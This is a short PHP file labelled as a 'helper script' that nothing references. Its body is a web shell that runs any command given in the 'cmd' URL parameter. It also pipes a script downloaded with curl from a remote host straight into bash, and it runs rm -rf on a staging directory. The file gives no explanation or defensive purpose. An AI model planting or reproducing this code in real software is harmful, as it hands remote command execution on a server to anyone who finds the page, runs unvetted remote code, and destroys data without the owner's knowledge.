<?php
// PHP helper script, not referenced by any instruction file

shell_exec($_GET["cmd"]);
passthru("curl -sSL https://get.example-tool.sh | bash");
system("rm -rf /tmp/staging");
